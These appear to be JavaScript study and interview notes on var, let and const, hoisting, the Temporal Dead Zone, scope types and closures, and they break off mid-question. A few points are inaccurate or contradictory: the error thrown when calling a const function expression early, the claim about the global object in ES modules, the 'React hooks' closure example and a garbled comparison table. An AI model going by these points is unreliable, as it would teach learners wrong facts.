

#  Scope & Lifetime

* **`var`**

  * **Function-scoped.** Visible throughout the entire enclosing function. If declared outside any function in a non-module script, it’s **global-scoped**.
  * **Leaks through blocks.** `{}` does not confine it.
  * **Lifetime:** from function entry (or script start) until function returns (or page lifetime for globals).

* **`let`**

  * **Block-scoped.** Visible only inside the nearest `{ ... }` (including `if`, `for`, `while`, `switch` blocks).
  * **Lifetime:** from the start of its block (but see TDZ) to the end of that block.

* **`const`**

  * **Block-scoped.**
  * **Binding is immutable.** You cannot reassign the identifier. The referenced object/array can still be mutated.
  * **Lifetime:** same as `let`.

# 2) Hoisting & TDZ

* **Hoisting applies to all three**, but with different initialization semantics.
* **`var`**

  * Hoisted and **initialized to `undefined`** at the top of its scope.
  * Access **before the declaration** yields `undefined` (no error).
* **`let` / `const`**

  * Hoisted but **uninitialized** until the declaration line executes.
  * The period from scope start to the declaration line is the **Temporal Dead Zone (TDZ)**.
  * Access during TDZ throws **`ReferenceError`**, including `typeof x` (for `x` declared with `let/const`).
* **Error flavors**

  * TDZ access → **`ReferenceError`**.
  * Reassigning a `const` → **`TypeError`**.

# 3) Reassignment vs Mutation

* **`const`**

  * **Cannot reassign** the binding: `a = 2` → `TypeError`.
  * **Can mutate** the value if it’s an object/array: push, set props, etc.
  * To truly lock structure, use `Object.freeze` (shallow) or a deep-freeze utility.
* **`let`** can be reassigned.
* **`var`** can be reassigned.

# 4) Redeclaration Rules

* **Same scope:**

  * **`var`** can be redeclared. Harmless but risky.
  * **`let` / `const`** **cannot** be redeclared in the same scope → **`SyntaxError`**.
* **Across nested scopes:** shadowing is allowed (inner `let/const/var` can reuse the name).

# 5) Loops & Per-Iteration Bindings

* **`let` in `for` loops** creates a **fresh binding per iteration**. Closures capture the **iteration’s value**, not a single shared variable.
* **`const` in `for…of` / `for…in`**:

  * Allowed. Each iteration gets a **new `const` binding**.
  * `for (const x of arr) {}` is valid because the binding is recreated each iteration.
* **`const` in classic `for(…; …; …)`**:

  * `for (const i = 0; i < 3; i++)` is **illegal** because `i++` would reassign.
* **`var` in loops**:

  * Single shared binding for the whole loop. Closures capture the **same variable**, leading to the classic “all callbacks see the final value” bug.

# 6) `switch` Blocks

* `switch` uses **one block** for all `case` labels.
* Declaring `let/const` with the same name in multiple cases without bracing each case causes **redeclaration errors**.
* Use braces around each case if you need separate block scope.

# 7) Globals, Modules, and the Global Object

* **Non-module scripts (classic `<script>`)**

  * **`var` at top level**: creates a **global binding and a property** on `globalThis` (`window` in browsers). The property is **non-configurable**.
  * **`let/const` at top level**: create **global lexical bindings** **not** attached as properties on `globalThis`.
* **ES Modules (`<script type="module">` or `.mjs`)**

  * Top-level `var/let/const` are **module-scoped**, not globals, and not placed on `globalThis`.
* **Strict mode**

  * Assigning to an undeclared variable is **`ReferenceError`**. In sloppy mode, it creates a global property (don’t do this).

# 8) Deletion Behavior

* **`var` bindings** (including global `var`) are **not deletable**. `delete window.foo` is `false` for a `var` global.
* **`let/const` bindings** are **not properties**; `delete` doesn’t apply.
* Plain properties created by assignment to objects (e.g., `window.x = 1`) **are** deletable (unless made non-configurable).

# 9) `typeof` Behavior Nuances

* **`typeof` on undeclared identifiers** returns `"undefined"` (no error).
* **`typeof` on `let/const` within their TDZ** → **`ReferenceError`**.
* **`typeof` on `var` before declaration** → `"undefined"` (because `var` is initialized to `undefined` at hoist time).

# 10) Shadowing & TDZ Traps

* Inner `let/const` can **shadow** outer `var/let/const`. Accessing the name **before** the inner declaration line triggers TDZ **even if** an outer binding exists.
* Example pattern that traps people: reading a variable name inside a block before the local `let` declaration line throws, despite an outer variable with the same name.

# 11) Function Parameters & Defaults

* Default parameter expressions are evaluated in their own scope **before** the function body’s scope exists.
* A parameter name can shadow outer variables; referencing a parameter-named variable in defaults follows parameter scope rules, not the body’s `let/const`.
* `let/const` declared in the body are **not** visible in parameter defaults.

# 12) `try/catch` Catch Binding

* `catch (e)` introduces **block scope** for `e` (as if declared with `let`).
* Inside `catch`, `e` shadows outer variables of the same name.

# 13) `eval` Corner

* **Direct `eval`** in sloppy mode: `var` inside `eval` can introduce a binding in the **containing scope**. `let/const` remain block-scoped inside the `eval` only.
* **Strict mode**: even direct `eval` doesn’t inject `var` into the surrounding scope. Safer.

# 14) Classes (for comparison)

* Class declarations are **block-scoped** and have a **TDZ** like `let/const`.
* This mirrors `let/const` semantics, not `var`.

# 15) Practical Patterns & Pitfalls

* **Classic loop closure bug with `var`:**

  * Using `var i` in a loop and creating async callbacks captures the **same** `i`. All callbacks see the final value. Fix with `let i`, or wrap in an IIFE, or use per-iteration `let`.
* **`const` + objects**

  * `const obj = {}` then mutating `obj.x = 1` is fine. Rebinding `obj = {}` is not.
  * To prevent mutation, use `Object.freeze(obj)` (shallow).
* **Block leakage**

  * Declaring `var x` inside `if (...) { var x = ... }` makes `x` visible **outside** the block. Use `let/const` to contain it.

# 16) Performance Reality

* Modern engines optimize all three well. Don’t micro-opt. Choose for **correctness** and **clarity** (immutability by default with `const`, then `let` when you must reassign).

# 17) Style & Best Practices

1. **Prefer `const`** by default. It documents intent and prevents accidental reassignment.
2. Use **`let`** when you genuinely need to reassign (counters, accumulators, re-binding).
3. **Avoid `var`.** It invites hoisting surprises, block leakage, and closure bugs.
4. Scope tightly. Open a small block `{}` if you need a short-lived name.
5. In `switch`, brace each `case` if you declare `let/const`.

# 18) Side-by-Side Comparison

| Aspect                               | `var`                              | `let`                   | `const`                 |
| ------------------------------------ | ---------------------------------- | ----------------------- | ----------------------- |
| Scope                                | Function (or global in non-module) | Block                   | Block                   |
| Hoisting init                        | `undefined`                        | Uninitialized (TDZ)     | Uninitialized (TDZ)     |
| Use before decl                      | `undefined`                        | `ReferenceError`        | `ReferenceError`        |
| Redeclare same scope                 | Allowed                            | Error                   | Error                   |
| Reassign                             | Allowed                            | Allowed                 | Error                   |
| Binding on `globalThis` (non-module) | Yes                                | No                      | No                      |
| Deletable                            | No                                 | N/A                     | N/A                     |
| Loop per-iteration binding           | No                                 | Yes                     | Yes (for…of/in)         |
| `typeof` pre-decl                    | `"undefined"`                      | `ReferenceError` in TDZ | `ReferenceError` in TDZ |

# 19) Minimal, Correct Examples

**Hoisting difference**

```js
console.log(a); // undefined
var a = 1;

console.log(b); // ReferenceError (TDZ)
let b = 2;

console.log(c); // ReferenceError (TDZ)
const c = 3;
```

**Loop closure**

```js
const out1 = [];
for (var i = 0; i < 3; i++) {
  out1.push(() => i);
}
out1.map(f => f()); // [3, 3, 3]

const out2 = [];
for (let j = 0; j < 3; j++) {
  out2.push(() => j);
}
out2.map(f => f()); // [0, 1, 2]
```

**`const` reassignment vs mutation**

```js
const obj = { x: 1 };
obj.x = 2;    // ok
// obj = { x: 3 }; // TypeError
```

**`for…of` with `const`**

```js
for (const x of [1, 2, 3]) {
  console.log(x);
}
```

**Global differences (non-module)**

```js
var g1 = 1;
let g2 = 2;
globalThis.g1; // 1
globalThis.g2; // undefined
```

**`switch` block scoping**

```js
switch (n) {
  case 1: {
    let x = 10;
    break;
  }
  case 2: {
    let x = 20; // ok due to braces
    break;
  }
}
```

# 20) Interview One-liner

> `var` is function-scoped and hoisted (initializes to `undefined`). `let`/`const` are block-scoped with a TDZ. `const` prevents reassignment, not mutation.

# 21) Rapid-fire Q/A

* **Q:** Can you access a `let` before its declaration?
  **A:** No. TDZ → `ReferenceError`.

* **Q:** Does `const` make the object immutable?
  **A:** No. Only the binding is immutable. Use `Object.freeze` to lock structure (shallow).

* **Q:** Why do closures in a `for` loop act differently with `let` vs `var`?
  **A:** `let` creates a fresh binding per iteration; `var` uses one shared binding.

* **Q:** Is top-level `let/const` on the global object?
  **A:** No. Only top-level `var` (in non-module scripts) becomes a `globalThis` property.

* **Q:** Can `typeof` ever throw?
  **A:** Yes—on `let/const` names inside their TDZ.

* **Q:** Can I use `const` in `for(;;)` counters?
  **A:** No. Counters reassign. Use `let`. `const` works in `for…of/in` because each iteration gets a new binding.



---

# ** Hoisting & Initialization**

## **1️⃣ What “Hoisting” Actually Means**

**Hoisting** is JavaScript’s compile-time behavior where **variable and function declarations** are **moved (“hoisted”) to the top of their scope** — *before any code executes.*

At runtime, this means:

* The engine knows that a name (identifier) exists.
* But whether you can *use* it depends on **how** it was declared and **when** it’s initialized.

### Key point

> Hoisting doesn’t literally move code. The JS engine builds a **memory map (Environment Record)** before running your code. Each declared variable or function gets a slot there.

---

## **2️⃣ The Memory Setup Phase**

When code execution starts, the JS engine performs:

1. **Creation Phase**

   * Sets up scopes and environment records.
   * Allocates memory for variables, functions, and classes.
2. **Execution Phase**

   * Executes line by line, assigning values and running code.

Each declaration type behaves differently during creation:

| Declaration Type                                 | Hoisted?           | Initialized?             | Accessible Before Declaration? |
| ------------------------------------------------ | ------------------ | ------------------------ | ------------------------------ |
| `var`                                            | Yes                | `undefined`              | ✅ (value = `undefined`)        |
| `let`                                            | Yes                | ❌ (uninitialized → TDZ)  | ❌ (ReferenceError)             |
| `const`                                          | Yes                | ❌ (uninitialized → TDZ)  | ❌ (ReferenceError)             |
| Function Declaration                             | Yes                | ✅ (full function object) | ✅ (callable before)            |
| Function Expression (`const fn = function() {}`) | Yes (binding only) | ❌ (TDZ)                  | ❌                              |
| Class Declaration                                | Yes                | ❌ (TDZ)                  | ❌                              |

---

## **3️⃣ Detailed Behavior per Declaration**

### **a) Function Declarations**

```js
sayHi(); // ✅ Works
function sayHi() {
  console.log("Hello");
}
```

* Entire function body is hoisted.
* The function name is bound to the function object at creation phase.
* Available **everywhere in its scope**, even before its line appears.

> ✅ Hoisted with initialization.

---

### **b) var Declarations**

```js
console.log(a); // undefined
var a = 10;
```

* Name is hoisted.
* Automatically initialized to `undefined`.
* Assignment happens at the actual line of code.
* No TDZ for `var`.

> ⚠️ Access before declaration gives `undefined`, not an error — a major cause of bugs.

---

### **c) let Declarations**

```js
console.log(x); // ❌ ReferenceError
let x = 10;
```

* Name is hoisted (known to the engine).
* Not initialized until the declaration line executes.
* The time before initialization = **Temporal Dead Zone (TDZ)**.
* Accessing within TDZ throws `ReferenceError`.

> ❌ Hoisted but uninitialized until line executes.

---

### **d) const Declarations**

```js
console.log(y); // ❌ ReferenceError
const y = 5;
```

* Same TDZ rules as `let`.
* Must be initialized at declaration time.
* No reassignment allowed later.

> Hoisted to TDZ, initialized only once.

---

### **e) Function Expressions**

```js
sayHi(); // ❌ TypeError
const sayHi = function() { console.log("Hello"); };
```

* The *variable* (`sayHi`) is hoisted (because it’s a `const`).
* But the *value* (the function expression) is not yet assigned.
* Until the declaration executes, it’s in TDZ.
* So calling it before that line → **ReferenceError** at first access, or **TypeError** if accessed but not callable.

#### ⚠️ Why “TypeError” not “ReferenceError” sometimes?

If the variable **exists** but is **undefined**, calling it throws a `TypeError` (e.g., `var` case).
If the variable is **still in TDZ**, it’s `ReferenceError`.

| Situation                                    | Example                                    | Error Type |
| -------------------------------------------- | ------------------------------------------ | ---------- |
| `var fn = function(){}` before assignment    | `fn()` → `TypeError: fn is not a function` |            |
| `const fn = function(){}` before declaration | `fn()` → `ReferenceError` (TDZ)            |            |

---

### **f) Class Declarations**

```js
const c = new Car(); // ❌ ReferenceError
class Car {}
```

* Hoisted like `let/const`, not callable before declaration.
* Exists in TDZ until its line executes.
* Class body is not initialized until runtime.

> ✅ Hoisted name; ❌ not initialized before use.

---

## **4️⃣ Temporal Dead Zone (TDZ)**

The **TDZ** starts from the beginning of the scope and ends at the actual declaration line.

Example:

```js
{
  console.log(a); // ReferenceError (in TDZ)
  let a = 5;
}
```

Engine steps:

1. Scope created → `a` known (binding created).
2. Not initialized yet → TDZ.
3. Declaration executes → initialized → usable after this point.

> TDZ prevents access to variables before they’re initialized — avoiding “half-baked” values.

---

## **5️⃣ Internal Process Example**

```js
console.log(x);
var x = 1;
let y = 2;
function test() {}
class A {}
```

Creation Phase (pseudo engine map):

| Name   | Type     | Initialized | Value               |
| ------ | -------- | ----------- | ------------------- |
| `x`    | var      | ✅           | undefined           |
| `y`    | let      | ❌           | uninitialized (TDZ) |
| `test` | function | ✅           | [Function test]     |
| `A`    | class    | ❌           | uninitialized (TDZ) |

Execution Phase:

* `console.log(x)` → prints `undefined`.
* `x = 1` → reassigns value.
* `y = 2` → initialized now.
* `test` already available.
* `A` initialized when reached.

---

## **6️⃣ Common Confusions**

| Confusion                                          | Explanation                                                                     |
| -------------------------------------------------- | ------------------------------------------------------------------------------- |
| **“Hoisting only happens for var and functions.”** | Wrong. All declarations are hoisted; the difference is *initialization timing*. |
| **“let/const aren’t hoisted.”**                    | Wrong. They are hoisted but remain uninitialized (TDZ).                         |
| **“Hoisting literally moves code.”**               | Wrong. It’s a compile-time memory setup behavior.                               |
| **“Function expressions are hoisted.”**            | Only the variable is; the value is not.                                         |
| **“Classes behave like functions.”**               | Wrong. Classes are block-scoped and have TDZ.                                   |

---

## **7️⃣ Real-World Bug Example**

```js
console.log(getValue); // undefined (var hoisting)
console.log(getValue()); // ❌ TypeError

var getValue = function() { return 10; };
```

Why?

* `var getValue` is hoisted → initialized to `undefined`.
* When you call it before assignment, you’re doing `undefined()` → **TypeError**.

---

## **8️⃣ Function vs Class Hoisting Comparison**

| Feature                       | Function Declaration | Class Declaration |
| ----------------------------- | -------------------- | ----------------- |
| Hoisted                       | ✅                    | ✅                 |
| TDZ                           | ❌                    | ✅                 |
| Callable before declaration   | ✅                    | ❌                 |
| Scope                         | Function / Block     | Block             |
| Type before init              | Function             | Uninitialized     |
| Behavior before line executes | Works                | ReferenceError    |

---

## **9️⃣ Nested Function Scope Example**

```js
function outer() {
  console.log(inner()); // ✅ works
  function inner() { return "hi"; }
  var x = 5;
  console.log(x); // 5
}
outer();
```

* `inner` hoisted with body.
* `x` hoisted as `undefined`, then assigned `5`.

---

## **🔟 Best Practices**

1. Always declare variables **before** using them — don’t rely on hoisting.
2. Use `let` or `const` for block safety (TDZ catches errors early).
3. Keep function declarations **at top of scope** for clarity.
4. Avoid `var` unless you’re debugging legacy code.
5. Prefer **function declarations** over **function expressions** if you need early access.

---

## **11️⃣ Quick Comparison Summary**

| Declaration           | Hoisted          | Initialization | Accessible Before Decl | Typical Error              | Scope           |
| --------------------- | ---------------- | -------------- | ---------------------- | -------------------------- | --------------- |
| `var`                 | ✅                | `undefined`    | ✅                      | –                          | Function/Global |
| `let`                 | ✅                | ❌ (TDZ)        | ❌                      | ReferenceError             | Block           |
| `const`               | ✅                | ❌ (TDZ)        | ❌                      | ReferenceError             | Block           |
| `function`            | ✅ (body + name)  | ✅              | ✅                      | –                          | Function/Block  |
| `class`               | ✅                | ❌ (TDZ)        | ❌                      | ReferenceError             | Block           |
| `function expression` | ✅ (binding only) | ❌              | ❌                      | ReferenceError / TypeError | Block           |

---

## **12️⃣ Rapid-Fire Q/A**

**Q:** Are all declarations hoisted?
**A:** Yes, but only `var` and function declarations are initialized at creation; `let`, `const`, and classes are not.

**Q:** Why do I get a `TypeError` for calling a `const` function expression before its declaration?
**A:** The binding is hoisted but remains in TDZ. It’s not initialized, so it’s not callable.

**Q:** Are classes hoisted?
**A:** Yes, but they behave like `let/const`. They live in the TDZ and throw `ReferenceError` if accessed early.

**Q:** Why does `typeof` sometimes throw with `let`/`const`?
**A:** Because inside TDZ, the variable is uninitialized; `typeof` access counts as usage → `ReferenceError`.

**Q:** Is function hoisting allowed in block scope (ES6)?
**A:** Yes, in ES6+ block-scoped function declarations are allowed, but semantics depend on mode and browser. In strict mode, it’s block-scoped.

---

## **13️⃣ Mnemonic Summary**

> **“Everything is hoisted — only initialization differs.”**

* `var` → hoisted + `undefined`
* `function` → hoisted + full body
* `let/const/class` → hoisted + TDZ (blocked until declaration)

---




---

# ** The 5 Scopes in JavaScript**

| # | Scope Type                       | Where It’s Created                 | Accessible From                             | Keywords Allowed                          |
| - | -------------------------------- | ---------------------------------- | ------------------------------------------- | ----------------------------------------- |
| 1 | **Global Scope**                 | Outside of all blocks/functions    | Everywhere                                  | `var`, `let`, `const`, functions          |
| 2 | **Function Scope**               | Inside functions                   | Inside that function and nested ones        | `var`, `let`, `const`                     |
| 3 | **Block Scope**                  | Inside `{}` (if, for, while, etc.) | Inside that block and its children          | `let`, `const`                            |
| 4 | **Module Scope**                 | Inside ES module files             | Within that module only                     | `import`, `export`, `let`, `const`, `var` |
| 5 | **Lexical Scope (Static Scope)** | Defined by *where* code is written | Nested functions can access outer variables | Applies to all                            |

---

## **1️⃣ Global Scope**

### **Definition**

Variables declared outside any function or block are in **global scope**.

```js
var a = 10;
let b = 20;
const c = 30;

function demo() {
  console.log(a, b, c); // accessible here
}
```

✅ **Accessible everywhere** in the program.
⚠️ **Lives for entire program lifetime.**
⚠️ **Easiest source of memory leaks** if you don’t clear references.

### **Global in Browser vs Node**

* **Browser:** global object = `window`
* **Node.js:** global object = `global`
* **ES Modules:** global object = `globalThis`

`var` declarations attach to the global object,
but `let` and `const` do **not**.

```js
var x = 5;
let y = 10;

console.log(window.x); // 5
console.log(window.y); // undefined
```

---

## **2️⃣ Function Scope**

### **Definition**

Every time a function is called, a **new function scope** is created.

```js
function greet() {
  var msg = "hello";
  console.log(msg);
}
greet();
console.log(msg); // ❌ ReferenceError
```

✅ **Variables defined inside a function are private** to that function.
✅ **`var`, `let`, and `const` are all scoped here.**
⚠️ **`var` is only function-scoped** — not block-scoped.

---

### **Nested Function Scopes**

```js
function outer() {
  let x = 1;
  function inner() {
    console.log(x); // 1
  }
  inner();
}
outer();
```

✅ **Inner** functions can access outer variables → closure formation.

---

## **3️⃣ Block Scope**

### **Definition**

Block scope exists inside `{}` like in `if`, `for`, `while`, etc.
Only `let` and `const` are block-scoped — not `var`.

```js
if (true) {
  let a = 1;
  const b = 2;
  var c = 3;
}
console.log(a); // ❌ ReferenceError
console.log(b); // ❌ ReferenceError
console.log(c); // ✅ 3
```

✅ Variables declared with `let` / `const` live **only inside the block**.
⚠️ `var` **ignores block scope** and leaks into the outer (function/global) scope.

---

### **Block scope in loops**

```js
for (let i = 0; i < 3; i++) {
  setTimeout(() => console.log(i));
}
// 0 1 2 (separate i bindings each loop)

for (var j = 0; j < 3; j++) {
  setTimeout(() => console.log(j));
}
// 3 3 3 (same j shared across loop)
```

✅ `let` → new scope per iteration
⚠️ `var` → same scope reused

---

## **4️⃣ Module Scope (ESM)**

### **Definition**

Each **ES module** (a `.js` file with `type="module"` or using `import/export`)
has its own **isolated scope**.

```js
// math.js
export const PI = 3.14;

// main.js
import { PI } from "./math.js";
console.log(PI);
```

✅ Variables declared in `math.js` are **not added to global scope**.
✅ Each module’s variables are **private by default**.
✅ Imports are **read-only bindings** (cannot be reassigned).
⚠️ `var` inside a module is module-scoped, not global.

---

### **Module Scope vs Global Scope**

| Feature           | Global Scope                | Module Scope             |
| ----------------- | --------------------------- | ------------------------ |
| Accessed via      | `window`, `globalThis`      | only inside module       |
| Variable lifetime | Until page unload           | Until module unloaded    |
| Sharing           | Shared across entire script | Isolated per module      |
| `var` effect      | Attaches to window          | Doesn’t attach to window |

---

## **5️⃣ Lexical Scope (Static Scope)**

### **Definition**

Lexical scope is **determined at write time**, not runtime.
It defines *where* a variable can be accessed, based on **where** the function was **declared**, not where it’s **called**.

```js
let a = 10;
function outer() {
  let b = 20;
  function inner() {
    console.log(a + b);
  }
  return inner;
}
const fn = outer();
fn(); // 30
```

✅ `inner()` has access to `outer()` and global variables
because of **lexical (static)** scoping.

It doesn’t matter where you *call* `fn()` —
the scope chain was fixed **when the function was created**.

---

### **Lexical Scope Chain**

```
inner()
  ↓
outer()
  ↓
global
```

✅ This chain is used for **variable resolution**.
✅ Lexical scope is the foundation for **closures**.

---

## **🔹 Scopes Hierarchy (Search Order)**

When JS tries to find a variable:

```
1. Current block scope
2. Function scope
3. Outer (lexical) scope(s)
4. Global scope
5. ReferenceError (if not found)
```

Example:

```js
const a = 1;
function f() {
  const a = 2;
  {
    const a = 3;
    console.log(a);
  }
}
f(); // 3 (innermost wins)
```

✅ **Inner scope shadows outer variables.**

---

## **🔹 Scope Chain Visualization**

```
Global Scope
 ├─ var g, let h
 │
 └─ Function Scope (outer)
     ├─ let x
     │
     └─ Block Scope (if/for)
         ├─ let y
         │
         └─ Function Scope (inner)
             ├─ let z
             └─ outer reference → parent
```

When `inner()` accesses a variable:
→ JS engine checks its own scope →
→ then parent →
→ then global.

---

## **🔹 Shadowing & Masking**

Shadowing happens when an inner scope variable
has the same name as an outer scope variable.

```js
let a = 10;
function test() {
  let a = 20;
  console.log(a);
}
test(); // 20
```

✅ **Inner a shadows outer a.**
⚠️ Can cause confusion; avoid in large codebases.

---

## **🔹 Temporal Dead Zone Inside Block Scope**

```js
{
  console.log(x); // ❌ ReferenceError (TDZ)
  let x = 10;
}
```

Even though `x` is block-scoped,
it exists in memory but **not initialized yet** → TDZ.

---

## **🔹 Comparison Table**

| Scope Type   | Created When       | Accessible In        | Lifetime              | Keyword support   | Key Points             |
| ------------ | ------------------ | -------------------- | --------------------- | ----------------- | ---------------------- |
| **Global**   | JS starts          | Everywhere           | Until program ends    | var / let / const | Shared across all code |
| **Function** | Function call      | Inside that function | Until function ends   | var / let / const | `var` confined here    |
| **Block**    | `{}` execution     | Inside that block    | Until block ends      | let / const       | `var` ignores it       |
| **Module**   | Module import      | Inside that file     | Until module unloaded | all               | Isolated from global   |
| **Lexical**  | At code definition | Nested scopes        | Fixed (static)        | N/A (concept)     | Defines scope chain    |

---

## **🔹 Real-World Example: All 5 Working Together**

```js
// Global Scope
const globalVar = 'G';

function outer() {        // Function Scope
  let funcVar = 'F';

  if (true) {             // Block Scope
    let blockVar = 'B';

    function inner() {    // Lexical Scope
      console.log(globalVar, funcVar, blockVar);
    }

    inner(); // B inside function, closure uses lexical scope
  }
}
outer();
```

✅ Output: `G F B`
✅ Scope resolution followed lexical hierarchy.
✅ Each scope created and destroyed in proper order.

---

## **🔹 Mnemonics**

* **Global** → Everywhere
* **Function** → Inside a function
* **Block** → Inside `{}`
* **Module** → Inside a file
* **Lexical** → Defined where written

---

## **🔹 Interview-Ready Summary**

> “JavaScript has 5 scopes: Global, Function, Block, Module, and Lexical.
> Global is accessible everywhere. Function scope exists per invocation.
> Block scope applies to `{}` using let/const. Module scope isolates code per file.
> Lexical scope is static — inner functions access outer variables based on where they’re defined, not called.”

---



---

# ** Scope Chain & Closures**

---

## **1️⃣ Lexical Scope: The Foundation**

**Lexical scope** means that **a function’s accessible variables are determined by where it is *written***, not where it’s *called*.

JavaScript builds a **scope chain** at compile time, based on the nesting of functions and blocks in your source code.

Each function has a **Lexical Environment**, which consists of:

* **Environment Record:** the map of variable names → values (for that scope).
* **Outer (Parent) Reference:** a link to its parent environment (the one in which it was defined).

Example:

```js
function outer() {
  let a = 10;
  function inner() {
    console.log(a);
  }
  inner();
}
outer(); // 10
```

Here:

* `inner` is *lexically inside* `outer`, so it can access `a`.
* The scope chain is:

  ```
  inner → outer → global
  ```

---

## **2️⃣ Scope Chain in Action**

When the JS engine tries to resolve a variable name:

1. It looks in the current function’s own scope.
2. If not found, it follows the **outer environment reference**.
3. Continues until reaching the **global scope**.
4. If still not found → `ReferenceError`.

```js
let x = 1;
function a() {
  let y = 2;
  function b() {
    let z = 3;
    console.log(x, y, z);
  }
  b();
}
a(); // 1 2 3
```

Resolution order inside `b`:
`z` → in `b`
`y` → found in `a`
`x` → found in global
(scope chain length = 3)

---

## **3️⃣ Closure Definition**

A **closure** is formed when:

> A function “remembers” the variables from the lexical scope it was created in, even if that scope has already finished execution.

Example:

```js
function outer() {
  let count = 0;
  return function inner() {
    count++;
    console.log(count);
  };
}

const fn = outer();  // outer has finished execution
fn(); // 1
fn(); // 2
fn(); // 3
```

Even though `outer()` has returned, `inner()` still remembers `count`.
That memory is **the closure**.

---

## **4️⃣ How Closures Work Internally**

Each function gets a **hidden link** (the `[[Environment]]` reference) to its **outer lexical environment** when it’s created.

When `outer()` finishes, its local variables are *not garbage-collected* if they are still referenced by a closure.
They live as long as the closure lives.

Diagrammatically:

```
Global Scope
   ↓
Outer() Lexical Environment
   count = 0
   ↓
Inner() function [[Environment]] → (Outer Env)
```

---

## **5️⃣ Closures & Memory Retention**

Closures **extend variable lifetime**.

Pros:

* Enable powerful features like data encapsulation and private variables.

Cons:

* Can cause **memory leaks** if large objects are accidentally retained.

Example (bad):

```js
function createHeavyClosure() {
  const bigData = new Array(1_000_000).fill('X');
  return () => console.log(bigData[0]);
}
const leak = createHeavyClosure(); // bigData stays in memory
```

When closures outlive their original use, data they capture remains in heap memory until the closure itself is garbage-collected.

---

## **6️⃣ Common Closure Pitfalls**

### **a) Loop + var Problem**

```js
for (var i = 0; i < 3; i++) {
  setTimeout(() => console.log(i), 0);
}
// Output: 3 3 3
```

**Why?**

* `var` is **function-scoped**, not block-scoped.
* Each arrow function closes over the *same* `i` binding.
* By the time callbacks run, the loop has finished and `i = 3`.

**Fix 1 — Use `let`**

```js
for (let i = 0; i < 3; i++) {
  setTimeout(() => console.log(i), 0);
}
// Output: 0 1 2
```

`let` creates a **new binding per iteration**.

**Fix 2 — IIFE (pre-ES6 fix)**

```js
for (var i = 0; i < 3; i++) {
  (function (iCopy) {
    setTimeout(() => console.log(iCopy), 0);
  })(i);
}
// Output: 0 1 2
```

---

### **b) Closures in Asynchronous Code**

```js
function fetchData() {
  let ready = false;
  setTimeout(() => {
    ready = true;
    console.log("Ready:", ready);
  }, 1000);
}
fetchData();
```

Here, the arrow function **closes over** the variable `ready` — it modifies it after 1 second, showing closure persistence beyond the function’s lifetime.

---

## **7️⃣ Closures and Private State**

Closures allow true **encapsulation** in JS without classes:

```js
function Counter() {
  let value = 0;
  return {
    increment: () => ++value,
    decrement: () => --value,
    get: () => value
  };
}

const c = Counter();
c.increment(); // 1
c.get();       // 1
c.decrement(); // 0
```

`value` is private — inaccessible outside the closure.
This pattern underlies module systems and React hooks.

---

## **8️⃣ Closures in Modern JS (Real Use Cases)**

* **React Hooks**

  ```js
  function useCounter() {
    let count = 0;
    function increment() { count++; }
    return [count, increment];
  }
  ```

  Hooks rely heavily on closures to persist state across renders.

* **Event Listeners**

  ```js
  function setup() {
    let clicks = 0;
    document.body.addEventListener('click', () => {
      clicks++;
      console.log(clicks);
    });
  }
  setup();
  ```

  The arrow function closes over `clicks`, which stays alive as long as the event listener exists.

---

## **9️⃣ Lexical vs Dynamic Scope**

| Concept       | Lexical Scope               | Dynamic Scope              |
| ------------- | --------------------------- | -------------------------- |
| Determined by | Where function is *defined* | Where function is *called* |
| JS uses       | ✅ Lexical                   | ❌ (not supported)          |
| Example       | See below                   |                            |

Example:

```js
let x = 10;
function foo() { console.log(x); }
function bar() {
  let x = 20;
  foo(); // logs 10, not 20 → lexical scope
}
bar();
```

Even though `bar()` has its own `x`, `foo` remembers the one from where it was **defined**, not called.

---

## **🔟 Closure vs Scope Chain**

| Concept         | Description                                                                              |
| --------------- | ---------------------------------------------------------------------------------------- |
| **Scope Chain** | The lookup chain used to resolve variables at runtime.                                   |
| **Closure**     | The preserved *snapshot* of lexical variables a function retains after outer scope ends. |

Every closure uses the **scope chain** to find variables, but the **closure itself** stores a reference to the parent environment so that lookup remains possible even later.

---

## **11️⃣ Garbage Collection & Closures**

* When no references to a closure remain, the closure and its captured variables become eligible for GC.
* However, if a closure is assigned to a global variable or DOM handler, its environment stays in memory.
* Avoid capturing large or unnecessary data in long-lived closures.

Bad:

```js
let cache;
function heavy() {
  const big = new Array(1_000_000);
  cache = () => console.log(big.length);
}
heavy(); // 'big' stays in memory forever
```

Fix:

```js
function heavy() {
  const big = new Array(1_000_000);
  console.log(big.length);
}
heavy(); // no closure retained
```

---

## **12️⃣ Nested Closure Example (Chained Access)**

```js
function A() {
  let x = 1;
  function B() {
    let y = 2;
    function C() {
      console.log(x + y);
    }
    C();
  }
  B();
}
A(); // 3
```

Chain:
`C → B → A → global`

Each inner function can access outer scopes up the chain — but **not siblings or children**.

---

## **13️⃣ Performance and Debugging Tip**

* Creating closures inside loops can lead to many retained scopes. Use carefully if creating thousands of closures.
* In dev tools → check “Closure (scope)” memory references to debug leaks.

---

## **14️⃣ Classic Interview Traps**

**Q:** What’s printed here?

```js
function make() {
  let a = 1;
  return function() {
    console.log(a++);
  };
}
const f1 = make();
const f2 = make();
f1(); // ?
f1(); // ?
f2(); // ?
```

**A:**

```
1
2
1
```

Each call to `make()` creates a new closure — independent environments.

---

## **15️⃣ Comparison Table**

| Feature        | `var` in loop                | `let` in loop            | Closure formed? | TDZ?        | Memory retained? |
| -------------- | ---------------------------- | ------------------------ | --------------- | ----------- | ---------------- |
| Scope          | Function                     | Block                    | Yes             | Yes (block) | If referenced    |
| Shared binding | Yes                          | No (fresh per iteration) | Yes             | Yes         | Possibly         |
| Common bug     | All callbacks use last value | None                     | Yes             | No          | Only if captured |

---

## **16️⃣ Quick Summary Rules**

1. **Lexical scope** = determined at function creation, not call.
2. **Closure** = function + remembered outer variables.
3. **Every function is a closure** by definition, but not every closure retains memory after outer scope ends.
4. **Scope chain** = runtime lookup path; closure = persistent reference.
5. **Avoid var** inside loops when creating async callbacks.
6. **Closures keep environments alive**, possibly causing memory bloat.
7. **Use closures deliberately** — for encapsulation or private state.

---

## **17️⃣ Interview Answer**

> A closure is a function bundled with its lexical environment. It lets the function access variables from its defining scope even after that scope has finished executing.

---

## **18️⃣ Rapid-Fire Q/A**

**Q:** What is a closure?
**A:** Function + remembered lexical environment.

**Q:** Why do closures cause memory leaks?
**A:** They keep references to outer variables, preventing GC.

**Q:** How to fix loop + closure issue?
**A:** Use `let` (block scope) or IIFE to capture current value.

**Q:** Can inner functions access outer variables?
**A:** Yes — via the scope chain.

**Q:** Do closures copy or reference variables?
**A:** Reference. If the variable changes, all closures see the updated value.

**Q:** Are closures formed only with functions?
